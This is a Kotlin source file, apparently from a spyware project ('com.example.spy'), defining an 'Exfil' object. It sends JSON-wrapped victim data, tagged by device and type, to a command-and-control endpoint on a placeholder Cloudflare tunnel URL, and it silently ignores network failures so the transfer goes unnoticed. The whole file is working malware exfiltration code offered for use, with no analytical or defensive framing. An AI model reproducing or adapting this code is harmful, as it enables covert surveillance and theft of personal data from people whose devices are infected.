package com.example.spy

import okhttp3.*
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONObject
import java.io.IOException

object Exfil {
    private const val C2 = "https://YOUR-TUNNEL.trycloudflare.com/collect"
    private const val BOT_TOKEN = "device-01"
    private val client = OkHttpClient()

    fun send(type: String, payload: Any) {
        val json = JSONObject().apply {
            put("device", BOT_TOKEN); put("type", type)
            put("ts", System.currentTimeMillis()); put("data", payload)
        }
        val req = Request.Builder().url(C2)
            .post(json.toString().toRequestBody("application/json".toMediaType())).build()
        client.newCall(req).enqueue(object : Callback {
            override fun onFailure(c: Call, e: IOException) {}
            override fun onResponse(c: Call, r: Response) { r.close() }
        })
    }
}
